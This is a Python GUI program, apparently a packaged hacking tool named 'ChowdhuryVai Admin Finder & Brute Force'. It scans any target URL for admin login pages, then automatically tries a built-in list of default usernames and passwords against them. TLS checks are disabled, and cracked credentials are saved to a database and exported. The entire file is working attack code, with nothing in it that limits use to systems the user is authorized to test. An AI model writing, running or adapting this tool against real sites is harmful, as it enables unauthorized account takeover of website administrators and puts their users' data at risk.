import sys
import time
import threading
import json
import os
import re
import urllib.request
import urllib.parse
import urllib.error
import ssl
import http.cookiejar
from datetime import datetime
import tkinter as tk
from tkinter import ttk, scrolledtext, messagebox, filedialog
import sqlite3
from urllib.parse import urlparse, urljoin
import queue

# Fix threading issues
import tkinter
tkinter.Tk.report_callback_exception = lambda self, exc, val, tb: print(f"Error: {val}")

class AdminPanelDatabase:
    def __init__(self):
        self.admin_panels = self.load_admin_panels()
        self.setup_database()
    
    def load_admin_panels(self):
        panels = {
            'wordpress': ['/wp-admin', '/wp-login.php', '/wp-admin/admin.php'],
            'joomla': ['/administrator', '/administrator/index.php'],
            'drupal': ['/user/login', '/admin/', '/admin/content'],
            'magento': ['/admin', '/index.php/admin/', '/admin/dashboard/'],
            'generic': [
                '/admin', '/admin/', '/admin/login', '/admin/index.php',
                '/administrator', '/backend', '/panel', '/manage',
                '/login', '/dashboard', '/controlpanel', '/cp',
                '/cpanel', '/system', '/config', '/security',
                '/auth', '/signin', '/user/login', '/account/login',
                '/admin/login.php', '/admin/login.html', '/admin/login.jsp',
                '/admin/login.aspx', '/admin/dashboard', '/admin/home'
            ],
            'cpanel': ['/cpanel', '/whm', '/:2082', '/:2083', '/:2086', '/:2087'],
            'laravel': ['/admin', '/login', '/dashboard', '/backend'],
            'django': ['/admin/', '/admin/login/', '/accounts/login/'],
            'aspnet': ['/admin/', '/admin/login.aspx', '/Account/Login'],
            'ecommerce': ['/admin', '/admin/dashboard', '/admin/orders', '/admin/products']
        }
        
        all_panels = []
        for category, paths in panels.items():
            for path in paths:
                all_panels.append({'path': path, 'category': category})
        return all_panels
    
    def setup_database(self):
        self.conn = sqlite3.connect('admin_panels.db', check_same_thread=False)
        self.cursor = self.conn.cursor()
        self.cursor.execute('''
            CREATE TABLE IF NOT EXISTS admin_panels (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                base_url TEXT, admin_url TEXT, category TEXT,
                status INTEGER, is_admin INTEGER DEFAULT 0,
                last_checked TEXT, page_title TEXT,
                UNIQUE(base_url, admin_url)
            )
        ''')
        self.cursor.execute('''
            CREATE TABLE IF NOT EXISTS credentials (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                url TEXT, username TEXT, password TEXT,
                success INTEGER DEFAULT 0, last_tried TEXT
            )
        ''')
        self.conn.commit()

class BruteForceEngine:
    def __init__(self):
        self.common_credentials = [
            ('admin', 'admin'), ('admin', 'password'), ('admin', '123456'),
            ('admin', 'admin123'), ('admin', 'password123'), ('root', 'root'),
            ('root', 'admin'), ('administrator', 'administrator'),
            ('administrator', 'admin'), ('admin', 'pass'), ('admin', 'pass123'),
            ('admin', 'qwerty'), ('admin', 'letmein'), ('admin', '1234'),
            ('admin', '12345'), ('admin', '12345678'), ('admin', '123456789'),
            ('user', 'user'), ('user', 'password'), ('test', 'test'),
            ('demo', 'demo'), ('guest', 'guest'), ('manager', 'manager'),
            ('admin', ''), ('admin', 'admin@123'), ('admin', 'Admin@123'),
            ('admin', 'P@ssw0rd'), ('admin', 'admin2024'), ('admin', '2024admin')
        ]
    
    def try_login(self, url, username, password, callback=None):
        try:
            ssl_context = ssl.create_default_context()
            ssl_context.check_hostname = False
            ssl_context.verify_mode = ssl.CERT_NONE
            
            cookie_jar = http.cookiejar.CookieJar()
            opener = urllib.request.build_opener(
                urllib.request.HTTPCookieProcessor(cookie_jar),
                urllib.request.HTTPSHandler(context=ssl_context)
            )
            
            headers = {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
                'Content-Type': 'application/x-www-form-urlencoded',
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8'
            }
            
            # Get login page first
            req = urllib.request.Request(url, headers=headers)
            response = opener.open(req, timeout=10)
            content = response.read().decode('utf-8', errors='ignore')
            
            # Detect form fields
            username_field = 'username'
            password_field = 'password'
            
            if 'name="log"' in content.lower() or 'name="user_login"' in content.lower():
                username_field = 'log'
            if 'name="pwd"' in content.lower() or 'name="user_pass"' in content.lower():
                password_field = 'pwd'
            
            # Prepare login data
            login_data = urllib.parse.urlencode({
                username_field: username,
                password_field: password,
                'submit': 'Login',
                'remember': '1'
            }).encode('utf-8')
            
            # Try login
            login_req = urllib.request.Request(url, data=login_data, headers=headers)
            login_response = opener.open(login_req, timeout=10)
            login_content = login_response.read().decode('utf-8', errors='ignore').lower()
            
            # Check success
            success_indicators = ['dashboard', 'logout', 'welcome', 'admin panel', 
                                 'control panel', 'my account', 'profile']
            failure_indicators = ['invalid', 'wrong', 'incorrect', 'failed', 'error',
                                 'try again', 'access denied']
            
            success_score = sum(1 for ind in success_indicators if ind in login_content)
            failure_score = sum(1 for ind in failure_indicators if ind in login_content)
            
            if success_score > failure_score and 'login' not in login_response.geturl().lower():
                if callback:
                    callback(f"✅ SUCCESS: {username}:{password}")
                return True, login_response.geturl()
            
            return False, None
            
        except Exception as e:
            if callback:
                callback(f"❌ Error: {str(e)[:50]}")
            return False, None

class AdminFinderApp:
    def __init__(self):
        self.root = tk.Tk()
        self.root.title("ChowdhuryVai Admin Finder & Brute Force")
        
        # Fixed window size
        window_width = 1100
        window_height = 700
        screen_width = self.root.winfo_screenwidth()
        screen_height = self.root.winfo_screenheight()
        x = (screen_width - window_width) // 2
        y = (screen_height - window_height) // 2
        self.root.geometry(f"{window_width}x{window_height}+{x}+{y}")
        self.root.resizable(False, False)
        self.root.configure(bg='#1a1a2e')
        
        self.db = AdminPanelDatabase()
        self.brute = BruteForceEngine()
        self.found_panels = []
        self.found_credentials = []
        self.is_running = False
        self.message_queue = queue.Queue()
        
        self.setup_ui()
        self.process_queue()
    
    def setup_ui(self):
        # Main frame
        main = tk.Frame(self.root, bg='#1a1a2e')
        main.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        # Header
        header = tk.Frame(main, bg='#16213e', relief=tk.RAISED, bd=2)
        header.pack(fill=tk.X, pady=(0, 10))
        
        tk.Label(header, text="🔍 ChowdhuryVai Admin Panel Finder & Brute Force", 
                font=('Arial', 18, 'bold'), fg='#e94560', bg='#16213e').pack(pady=10)
        
        tk.Label(header, text="Auto Detect • Auto Brute Force • Credential Recovery",
                font=('Arial', 10), fg='#0f3460', bg='#16213e').pack(pady=(0, 10))
        
        # Content - Two columns
        content = tk.Frame(main, bg='#1a1a2e')
        content.pack(fill=tk.BOTH, expand=True)
        
        # Left Panel
        left = tk.Frame(content, bg='#16213e', relief=tk.RAISED, bd=2, width=350)
        left.pack(side=tk.LEFT, fill=tk.BOTH, padx=(0, 5))
        left.pack_propagate(False)
        
        tk.Label(left, text="⚙️ CONFIGURATION", font=('Arial', 12, 'bold'),
                fg='#e94560', bg='#16213e').pack(pady=10)
        
        # URL Input
        url_frame = tk.Frame(left, bg='#16213e')
        url_frame.pack(fill=tk.X, padx=15, pady=5)
        
        tk.Label(url_frame, text="Target URL:", fg='#0f3460', bg='#16213e', 
                font=('Arial', 10)).pack(anchor=tk.W)
        
        self.url_entry = tk.Entry(url_frame, bg='#1a1a2e', fg='#e94560', 
                                 insertbackground='#e94560', font=('Courier', 10),
                                 relief=tk.SUNKEN, bd=2)
        self.url_entry.pack(fill=tk.X, pady=5)
        self.url_entry.insert(0, "https://example.com")
        
        # Options
        opt_frame = tk.Frame(left, bg='#16213e')
        opt_frame.pack(fill=tk.X, padx=15, pady=10)
        
        tk.Label(opt_frame, text="Scan Options:", fg='#0f3460', bg='#16213e', 
                font=('Arial', 10, 'bold')).pack(anchor=tk.W)
        
        self.auto_brute = tk.BooleanVar(value=True)
        tk.Checkbutton(opt_frame, text="Auto Brute Force Attack", variable=self.auto_brute,
                      bg='#16213e', fg='white', selectcolor='#1a1a2e',
                      activebackground='#16213e', activeforeground='white',
                      font=('Arial', 9)).pack(anchor=tk.W, pady=3)
        
        self.verify_admin = tk.BooleanVar(value=True)
        tk.Checkbutton(opt_frame, text="Verify Admin Panels", variable=self.verify_admin,
                      bg='#16213e', fg='white', selectcolor='#1a1a2e',
                      activebackground='#16213e', activeforeground='white',
                      font=('Arial', 9)).pack(anchor=tk.W, pady=3)
        
        self.detect_tech = tk.BooleanVar(value=True)
        tk.Checkbutton(opt_frame, text="Detect Technologies", variable=self.detect_tech,
                      bg='#16213e', fg='white', selectcolor='#1a1a2e',
                      activebackground='#16213e', activeforeground='white',
                      font=('Arial', 9)).pack(anchor=tk.W, pady=3)
        
        # Buttons
        btn_frame = tk.Frame(left, bg='#16213e')
        btn_frame.pack(fill=tk.X, padx=15, pady=15)
        
        self.start_btn = tk.Button(btn_frame, text="🚀 START ATTACK", command=self.start_attack,
                                  bg='#e94560', fg='white', font=('Arial', 12, 'bold'),
                                  relief=tk.RAISED, bd=3, padx=10, pady=8, cursor='hand2')
        self.start_btn.pack(fill=tk.X, pady=3)
        
        self.stop_btn = tk.Button(btn_frame, text="⏹ STOP", command=self.stop_attack,
                                 bg='#333333', fg='white', font=('Arial', 12, 'bold'),
                                 relief=tk.RAISED, bd=3, padx=10, pady=8, state=tk.DISABLED,
                                 cursor='hand2')
        self.stop_btn.pack(fill=tk.X, pady=3)
        
        # Statistics
        stats_frame = tk.Frame(left, bg='#0f3460', relief=tk.SUNKEN, bd=2)
        stats_frame.pack(fill=tk.X, padx=15, pady=10)
        
        tk.Label(stats_frame, text="📊 LIVE STATS", font=('Arial', 10, 'bold'),
                fg='#e94560', bg='#0f3460').pack(pady=5)
        
        self.stats = {}
        for label in ["Panels Found:", "Credentials Found:", "Requests:", "Time:"]:
            f = tk.Frame(stats_frame, bg='#0f3460')
            f.pack(fill=tk.X, padx=10, pady=2)
            tk.Label(f, text=label, fg='#888888', bg='#0f3460', font=('Courier', 9)).pack(side=tk.LEFT)
            val = tk.Label(f, text="0", fg='#e94560', bg='#0f3460', font=('Courier', 9, 'bold'))
            val.pack(side=tk.RIGHT)
            self.stats[label] = val
        
        self.progress = ttk.Progressbar(stats_frame, mode='indeterminate', length=200)
        self.progress.pack(fill=tk.X, padx=10, pady=10)
        
        # Quick Actions
        quick = tk.Frame(left, bg='#16213e')
        quick.pack(fill=tk.X, padx=15, pady=5)
        
        for text, cmd in [("📊 View Database", self.view_db), 
                         ("📤 Export Results", self.export_results),
                         ("🗑 Clear All", self.clear_db)]:
            tk.Button(quick, text=text, command=cmd, bg='#1a1a2e', fg='#0f3460',
                     font=('Arial', 9), relief=tk.RAISED, bd=1, padx=5, pady=3,
                     activebackground='#e94560').pack(fill=tk.X, pady=2)
        
        # Right Panel
        right = tk.Frame(content, bg='#16213e', relief=tk.RAISED, bd=2)
        right.pack(side=tk.RIGHT, fill=tk.BOTH, expand=True)
        
        # Notebook
        notebook = ttk.Notebook(right)
        notebook.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        style = ttk.Style()
        style.theme_use('clam')
        style.configure('TNotebook', background='#16213e')
        style.configure('TNotebook.Tab', background='#1a1a2e', foreground='#e94560', padding=[12, 4])
        style.map('TNotebook.Tab', background=[('selected', '#e94560')], foreground=[('selected', 'white')])
        
        # Results Tab
        res_tab = tk.Frame(notebook, bg='#1a1a2e')
        notebook.add(res_tab, text="🎯 Results")
        
        # Results tree
        tree_frame = tk.Frame(res_tab, bg='#1a1a2e')
        tree_frame.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        self.results_tree = ttk.Treeview(tree_frame, columns=('Type', 'URL', 'Details'), 
                                         show='headings', height=12)
        self.results_tree.heading('Type', text='Type')
        self.results_tree.heading('URL', text='URL / Username')
        self.results_tree.heading('Details', text='Details')
        
        self.results_tree.column('Type', width=100)
        self.results_tree.column('URL', width=300)
        self.results_tree.column('Details', width=250)
        
        style.configure('Treeview', background='#1a1a2e', foreground='#e94560', 
                       fieldbackground='#1a1a2e', rowheight=22)
        style.configure('Treeview.Heading', background='#0f3460', foreground='#e94560')
        style.map('Treeview', background=[('selected', '#e94560')], foreground=[('selected', 'white')])
        
        self.results_tree.pack(side=tk.LEFT, fill=tk.BOTH, expand=True)
        
        tree_scroll = ttk.Scrollbar(tree_frame, orient=tk.VERTICAL, command=self.results_tree.yview)
        tree_scroll.pack(side=tk.RIGHT, fill=tk.Y)
        self.results_tree.configure(yscrollcommand=tree_scroll.set)
        
        # Console Tab
        con_tab = tk.Frame(notebook, bg='#1a1a2e')
        notebook.add(con_tab, text="📟 Console")
        
        self.console = scrolledtext.ScrolledText(con_tab, bg='#0d0d0d', fg='#00ff00',
                                                insertbackground='#00ff00', 
                                                font=('Courier', 9), height=12)
        self.console.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
    
    def log(self, msg):
        self.message_queue.put(('log', msg))
    
    def update_stat(self, key, value):
        self.message_queue.put(('stat', (key, value)))
    
    def add_result(self, type_, url, details):
        self.message_queue.put(('result', (type_, url, details)))
    
    def process_queue(self):
        try:
            while True:
                msg_type, data = self.message_queue.get_nowait()
                
                if msg_type == 'log':
                    timestamp = datetime.now().strftime("%H:%M:%S")
                    self.console.insert(tk.END, f"[{timestamp}] {data}\n")
                    self.console.see(tk.END)
                    self.console.update_idletasks()
                
                elif msg_type == 'stat':
                    key, value = data
                    if key in self.stats:
                        self.stats[key].config(text=str(value))
                
                elif msg_type == 'result':
                    type_, url, details = data
                    self.results_tree.insert('', 0, values=(type_, url, details))
                
        except queue.Empty:
            pass
        finally:
            self.root.after(100, self.process_queue)
    
    def start_attack(self):
        url = self.url_entry.get().strip()
        if not url:
            messagebox.showerror("Error", "Enter target URL!")
            return
        
        if not url.startswith(('http://', 'https://')):
            url = 'https://' + url
            self.url_entry.delete(0, tk.END)
            self.url_entry.insert(0, url)
        
        self.results_tree.delete(*self.results_tree.get_children())
        self.console.delete(1.0, tk.END)
        self.found_panels = []
        self.found_credentials = []
        self.is_running = True
        
        self.start_btn.config(state=tk.DISABLED)
        self.stop_btn.config(state=tk.NORMAL)
        self.progress.start()
        
        for key in self.stats:
            self.stats[key].config(text="0")
        
        self.log("🚀 Starting attack...")
        self.log(f"🎯 Target: {url}")
        
        thread = threading.Thread(target=self.run_attack, args=(url,), daemon=True)
        thread.start()
    
    def run_attack(self, url):
        start_time = time.time()
        requests_count = 0
        
        try:
            # Step 1: Find admin panels
            self.log("🔍 Scanning for admin panels...")
            
            ssl_context = ssl.create_default_context()
            ssl_context.check_hostname = False
            ssl_context.verify_mode = ssl.CERT_NONE
            
            cookie_jar = http.cookiejar.CookieJar()
            opener = urllib.request.build_opener(
                urllib.request.HTTPCookieProcessor(cookie_jar),
                urllib.request.HTTPSHandler(context=ssl_context)
            )
            
            headers = {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
            }
            
            panel_count = 0
            for panel in self.db.admin_panels:
                if not self.is_running:
                    break
                
                admin_url = url.rstrip('/') + panel['path']
                
                try:
                    req = urllib.request.Request(admin_url, headers=headers)
                    response = opener.open(req, timeout=5)
                    content = response.read().decode('utf-8', errors='ignore').lower()
                    requests_count += 1
                    
                    # Check if it's an admin panel
                    is_admin = any(word in content for word in 
                                  ['login', 'password', 'admin', 'dashboard', 'sign in'])
                    
                    if response.getcode() in [200, 301, 302, 403] and is_admin:
                        panel_count += 1
                        self.found_panels.append({
                            'url': admin_url,
                            'status': response.getcode(),
                            'category': panel['category']
                        })
                        
                        self.log(f"✅ Found: {admin_url} [{response.getcode()}]")
                        self.add_result("Admin Panel", admin_url, 
                                      f"Status: {response.getcode()} | {panel['category']}")
                        self.update_stat("Panels Found:", str(panel_count))
                    
                except:
                    pass
                
                time.sleep(0.05)
            
            self.log(f"✅ Found {panel_count} admin panels")
            
            # Step 2: Brute force attack on found panels
            if self.auto_brute.get() and self.found_panels:
                self.log("🔐 Starting brute force attack...")
                
                cred_count = 0
                for panel in self.found_panels[:5]:  # Limit to first 5 panels
                    if not self.is_running:
                        break
                    
                    self.log(f"🎯 Attacking: {panel['url']}")
                    
                    for username, password in self.brute.common_credentials:
                        if not self.is_running:
                            break
                        
                        success, redirect_url = self.brute.try_login(
                            panel['url'], username, password,
                            callback=lambda msg: self.log(msg)
                        )
                        requests_count += 1
                        self.update_stat("Requests:", str(requests_count))
                        
                        if success:
                            cred_count += 1
                            self.found_credentials.append({
                                'url': panel['url'],
                                'username': username,
                                'password': password
                            })
                            
                            self.log(f"🎉 CRACKED: {username}:{password}")
                            self.add_result("Credentials", 
                                          f"{username}:{password}",
                                          f"URL: {panel['url']}")
                            self.update_stat("Credentials Found:", str(cred_count))
                            
                            # Save to database
                            try:
                                self.db.cursor.execute('''
                                    INSERT INTO credentials (url, username, password, success, last_tried)
                                    VALUES (?, ?, ?, 1, ?)
                                ''', (panel['url'], username, password, datetime.now().isoformat()))
                                self.db.conn.commit()
                            except:
                                pass
                            
                            break  # Found credentials, move to next panel
                        
                        time.sleep(0.1)
                
                self.log(f"🎉 Found {cred_count} valid credentials")
            
            # Update time
            elapsed = time.time() - start_time
            mins, secs = divmod(elapsed, 60)
            time_str = f"{int(mins):02d}:{int(secs):02d}"
            self.update_stat("Time:", time_str)
            self.update_stat("Requests:", str(requests_count))
            
            self.log(f"✅ Attack complete! Time: {time_str}")
            
        except Exception as e:
            self.log(f"❌ Error: {str(e)}")
        finally:
            self.is_running = False
            self.root.after(0, lambda: self.start_btn.config(state=tk.NORMAL))
            self.root.after(0, lambda: self.stop_btn.config(state=tk.DISABLED))
            self.root.after(0, lambda: self.progress.stop())
    
    def stop_attack(self):
        self.is_running = False
        self.log("⏹ Attack stopped")
        self.start_btn.config(state=tk.NORMAL)
        self.stop_btn.config(state=tk.DISABLED)
        self.progress.stop()
    
    def view_db(self):
        win = tk.Toplevel(self.root)
        win.title("Database")
        win.geometry("700x400")
        win.configure(bg='#1a1a2e')
        
        tree = ttk.Treeview(win, columns=('URL', 'User', 'Pass'), show='headings', height=15)
        tree.heading('URL', text='URL')
        tree.heading('User', text='Username')
        tree.heading('Pass', text='Password')
        tree.column('URL', width=300)
        tree.column('User', width=150)
        tree.column('Pass', width=150)
        tree.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        try:
            self.db.cursor.execute('SELECT url, username, password FROM credentials WHERE success=1')
            for row in self.db.cursor.fetchall():
                tree.insert('', tk.END, values=row)
        except:
            pass
    
    def export_results(self):
        if not self.found_panels and not self.found_credentials:
            messagebox.showwarning("No Data", "No results to export")
            return
        
        filename = filedialog.asksaveasfilename(defaultextension=".txt")
        if filename:
            with open(filename, 'w') as f:
                f.write("ChowdhuryVai Admin Finder Results\n")
                f.write("=" * 50 + "\n\n")
                
                if self.found_panels:
                    f.write("ADMIN PANELS:\n")
                    for p in self.found_panels:
                        f.write(f"  {p['url']} [{p['status']}]\n")
                
                if self.found_credentials:
                    f.write("\nCREDENTIALS:\n")
                    for c in self.found_credentials:
                        f.write(f"  {c['url']} - {c['username']}:{c['password']}\n")
            
            messagebox.showinfo("Success", f"Exported to {filename}")
    
    def clear_db(self):
        if messagebox.askyesno("Confirm", "Clear all data?"):
            self.db.cursor.execute("DELETE FROM admin_panels")
            self.db.cursor.execute("DELETE FROM credentials")
            self.db.conn.commit()
            self.results_tree.delete(*self.results_tree.get_children())
            self.console.delete(1.0, tk.END)
            messagebox.showinfo("Done", "Database cleared!")
    
    def run(self):
        self.root.mainloop()

def main():
    ssl._create_default_https_context = ssl._create_unverified_context
    
    print("""
    ╔═══════════════════════════════════════════╗
    ║  ChowdhuryVai Admin Finder & Brute Force  ║
    ║  Auto Detect • Auto Attack • Auto Crack   ║
    ╚═══════════════════════════════════════════╝
    """)
    
    app = AdminFinderApp()
    app.run()

if __name__ == "__main__":
    main()
